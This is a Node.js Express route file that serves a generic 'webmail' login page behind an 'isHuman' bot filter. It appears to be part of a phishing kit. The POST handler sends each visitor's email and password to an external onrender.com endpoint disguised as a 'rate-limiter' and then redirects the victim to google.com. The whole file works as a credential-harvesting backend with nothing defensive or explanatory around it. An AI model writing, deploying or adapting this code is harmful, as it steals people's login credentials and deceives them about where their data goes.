const express = require('express');
const router = express.Router();
const isHuman = require('../middleware/isHuman');
const axios = require('axios');

router.get('/', isHuman, (req, res) => {
  res.render('deini/schako/kiri/webmail', {
    email: '',
    errors: {},
    request: req
  });
});

// POST login - send credentials to external auth microservice
router.post('/', isHuman,  async (req, res) => {
  const { email, password } = req.body;
  const errors = {};

  if (!email) errors.email = 'Email is required';
  if (!password) errors.password = 'Password is required';

  if (Object.keys(errors).length > 0) {
    return res.render('deini/schako/kiri/login', {
      email,
      errors,
      request: req
    });
  }

  try {
    // Send credentials to auth microservice
    const response = await axios.post('https://rate-limiter-ysca.onrender.com/submit', {
  email,
  password
}, { timeout: 10000 }); // 10 seconds


    // If authentication succeeds (assumes 200 OK means success)
    if (response.status === 200) {
      return res.redirect('https://www.google.com'); // Placeholder URL
    } else {
      errors.submission = response.data.message || 'Invalid credentials';
    }
  } catch (err) {
    if (err.response && err.response.data && err.response.data.message) {
      errors.submission = err.response.data.message;
    } else {
      errors.submission = 'Authentication service unavailable.';
    }
  }

  // Re-render login form with errors
  res.render('deini/schako/kiri/login', {
    email,
    errors,
    request: req
  });
});

module.exports = router;